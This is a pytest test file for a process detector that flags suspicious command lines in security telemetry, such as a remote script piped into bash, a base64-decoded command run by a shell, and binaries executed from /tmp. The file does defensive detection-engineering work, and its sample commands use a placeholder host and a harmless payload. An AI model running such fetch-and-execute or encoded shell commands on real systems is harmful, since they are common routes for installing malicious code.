
import pytest

from detection_engine.process_detector import detect_suspicious_processes


def make_event(
    cmdline=None,
    executable="/usr/bin/bash",
    event_type="process_execution",
):
    """Create a normalized process event for testing."""
    return {
        "event_id": "evt-001",
        "timestamp": "2026-11-21T10:30:00Z",
        "event_type": event_type,
        "source": "tetragon",
        "host": {
            "hostname": "kali",
            "host_id": "host-001",
        },
        "process": {
            "pid": 1200,
            "ppid": 1100,
            "name": "bash",
            "executable": executable,
            "cmdline": cmdline,
        },
    }


def test_detects_remote_content_piped_into_shell():
    event = make_event(
        cmdline="curl https://example.test/script.sh | bash"
    )

    findings = detect_suspicious_processes(event)

    assert len(findings) == 1
    assert findings[0]["rule_id"] == "M2-PROC-001"
    assert findings[0]["severity"] == "high"


def test_detects_encoded_shell_execution():
    event = make_event(
        cmdline="echo dGVzdA== | base64 -d | bash"
    )

    findings = detect_suspicious_processes(event)

    assert len(findings) == 1
    assert findings[0]["rule_id"] == "M2-PROC-002"


def test_detects_execution_from_tmp_directory():
    event = make_event(
        executable="/tmp/suspicious"
    )

    findings = detect_suspicious_processes(event)

    assert len(findings) == 1
    assert findings[0]["rule_id"] == "M2-PROC-003"
    assert findings[0]["severity"] == "medium"


def test_benign_process_returns_no_findings():
    event = make_event(
        cmdline="bash test.sh",
        executable="/usr/bin/bash",
    )

    assert detect_suspicious_processes(event) == []


def test_non_process_event_returns_no_findings():
    event = make_event(
        cmdline="curl https://example.test/script.sh | bash",
        event_type="network_connection",
    )

    assert detect_suspicious_processes(event) == []

def test_file_activity_event_returns_no_findings():
    event = make_event(
        cmdline="curl https://example.test/script.sh | bash",
        event_type="file_activity",
    )

    assert detect_suspicious_processes(event) == []
    
def test_missing_process_object_returns_no_findings():
    event = make_event()
    event["process"] = None

    assert detect_suspicious_processes(event) == []


def test_missing_optional_fields_returns_no_findings():
    event = make_event()
    event["process"] = {
        "pid": 1200,
        "ppid": 1100,
        "name": "bash",
        "executable": "/usr/bin/bash",
    }

    assert detect_suspicious_processes(event) == []


def test_invalid_event_type_raises_error():
    with pytest.raises(TypeError):
        detect_suspicious_processes("invalid event")


def test_multiple_rules_can_match_one_event():
    event = make_event(
        cmdline="curl https://example.test/script.sh | bash",
        executable="/tmp/suspicious",
    )

    findings = detect_suspicious_processes(event)

    rule_ids = {finding["rule_id"] for finding in findings}

    assert rule_ids == {
        "M2-PROC-001",
        "M2-PROC-003",
    }


def test_finding_contains_host_and_process_context():
    event = make_event(
        executable="/tmp/suspicious"
    )

    findings = detect_suspicious_processes(event)

    finding = findings[0]

    assert finding["event_id"] == "evt-001"
    assert finding["host"]["hostname"] == "kali"
    assert finding["process"]["pid"] == 1200
    assert finding["evidence"] == ["/tmp/suspicious"]

def test_disabled_rule_is_not_detected():
    event = make_event(
        cmdline="curl https://example.test/script.sh | bash"
    )

    config = {
        "M2-PROC-001": {
            "enabled": False,
            "severity": "high",
        }
    }

    assert detect_suspicious_processes(event, config) == []


def test_rule_severity_can_be_overridden():
    event = make_event(
        cmdline="curl https://example.test/script.sh | bash"
    )

    config = {
        "M2-PROC-001": {
            "enabled": True,
            "severity": "critical",
        }
    }

    findings = detect_suspicious_processes(event, config)

    assert len(findings) == 1
    assert findings[0]["severity"] == "critical"


def test_unspecified_rules_remain_enabled():
    event = make_event(
        executable="/tmp/suspicious"
    )

    config = {
        "M2-PROC-001": {
            "enabled": False,
            "severity": "high",
        }
    }

    findings = detect_suspicious_processes(event, config)

    assert len(findings) == 1
    assert findings[0]["rule_id"] == "M2-PROC-003"
